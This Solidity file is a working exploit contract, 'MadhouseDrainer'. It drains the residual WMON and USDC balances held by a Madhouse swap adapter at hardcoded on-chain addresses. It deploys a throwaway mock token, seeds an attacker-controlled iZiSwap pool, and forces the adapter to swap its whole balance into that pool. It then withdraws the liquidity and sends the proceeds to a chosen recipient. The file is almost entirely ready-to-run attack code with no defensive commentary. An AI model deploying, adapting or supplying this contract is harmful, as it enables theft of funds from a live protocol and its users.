// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IERC20M {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IWMON is IERC20M {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IMadhouseAdapter {
    function swap(
        address tokenIn,
        uint256 amountIn,
        address tokenOut,
        uint256 minAmountOut,
        bytes calldata data,
        address recipient
    ) external payable;
}

interface IIziLiquidityManager {
    struct MintParam {
        address miner;
        address tokenX;
        address tokenY;
        uint24 fee;
        int24 pl;
        int24 pr;
        uint128 xLim;
        uint128 yLim;
        uint128 amountXMin;
        uint128 amountYMin;
        uint256 deadline;
    }

    function createPool(address tokenX, address tokenY, uint24 fee, int24 initialPoint)
        external
        returns (address);

    function mint(MintParam calldata p)
        external
        payable
        returns (uint256 lid, uint128 liquidity, uint256 amountX, uint256 amountY);

    function decLiquidity(uint256 lid, uint128 liquidDelta, uint256 amountXMin, uint256 amountYMin, uint256 deadline)
        external
        returns (uint256 amountX, uint256 amountY);

    function collect(address recipient, uint256 lid, uint128 amountXLim, uint128 amountYLim)
        external
        payable
        returns (uint256 amountX, uint256 amountY);
}

/// @dev Self-minted token used only to seed an attacker-controlled iZiSwap pool.
contract MockTokenM {
    string public constant name = "M";
    string public constant symbol = "M";
    uint8 public constant decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        require(a >= amount, "allowance");
        allowance[from][msg.sender] = a - amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @notice Reproducible, unprivileged drain of residual WMON / USDC held by a Madhouse adapter.
/// @dev Every call is sent from the user's own key via the guarded Foundry script. No privileged role,
///      signature, victim transaction or external funding source is required beyond the small LP seed.
contract MadhouseDrainer {
    address public constant ADAPTER = 0x478152a1F8cD3FDd75309CC642376ef9655d50b1;
    address public constant WMON = 0x3bd359C1119dA7Da1D913D1C4D2B7c461115433A;
    address public constant USDC = 0x754704Bc059F8C67012fEd69BC8A327a5aafb603;
    address public constant IZI_LM = 0x19b683A2F45012318d9B2aE1280d68d3eC54D663;

    receive() external payable {}

    function _deployAbove(address minAddr) internal returns (MockTokenM t) {
        for (uint256 i = 0; i < 200; i++) {
            MockTokenM cand = new MockTokenM();
            if (uint160(address(cand)) > uint160(minAddr)) {
                return cand;
            }
        }
        revert("no mock > tokenX");
    }

    function _drainWithSeed(address tokenX, uint128 xLim, address recipient) internal returns (uint256 out) {
        MockTokenM mock = _deployAbove(tokenX);
        mock.mint(address(this), 1e30);

        IIziLiquidityManager(IZI_LM).createPool(tokenX, address(mock), 10000, 0);
        IERC20M(tokenX).approve(IZI_LM, type(uint256).max);
        mock.approve(IZI_LM, type(uint256).max);

        (uint256 lid, uint128 liq,,) = IIziLiquidityManager(IZI_LM).mint(
            IIziLiquidityManager.MintParam({
                miner: address(this),
                tokenX: tokenX,
                tokenY: address(mock),
                fee: 10000,
                pl: -40000,
                pr: 40000,
                xLim: xLim,
                yLim: 1e30,
                amountXMin: 0,
                amountYMin: 0,
                deadline: block.timestamp
            })
        );

        uint256 adapterBal = IERC20M(tokenX).balanceOf(ADAPTER);
        if (adapterBal > 0) {
            IMadhouseAdapter(ADAPTER).swap(tokenX, adapterBal, address(mock), 0, hex"002710", address(this));
        }

        IIziLiquidityManager(IZI_LM).decLiquidity(lid, liq, 0, 0, block.timestamp);
        IIziLiquidityManager(IZI_LM).collect(address(this), lid, type(uint128).max, type(uint128).max);

        out = IERC20M(tokenX).balanceOf(address(this));
        require(IERC20M(tokenX).transfer(recipient, out), "transfer");
    }

    /// @notice Drain adapter WMON. Send a small native MON seed in msg.value (5 MON mirrors the PoC).
    function drainWMON(address recipient) external payable returns (uint256 out) {
        require(msg.value > 0, "need MON seed");
        IWMON(WMON).deposit{value: msg.value}();
        out = _drainWithSeed(WMON, uint128(msg.value), recipient);
    }

    /// @notice Drain adapter USDC. Caller must approve this contract for seedUSDC first (2 USDC mirrors PoC).
    function drainUSDC(uint256 seedUSDC, address recipient) external returns (uint256 out) {
        require(seedUSDC > 0, "need USDC seed");
        require(IERC20M(USDC).transferFrom(msg.sender, address(this), seedUSDC), "transferFrom");
        uint128 xLim = seedUSDC > 200_000 ? 200_000 : uint128(seedUSDC);
        out = _drainWithSeed(USDC, xLim, recipient);
    }
}
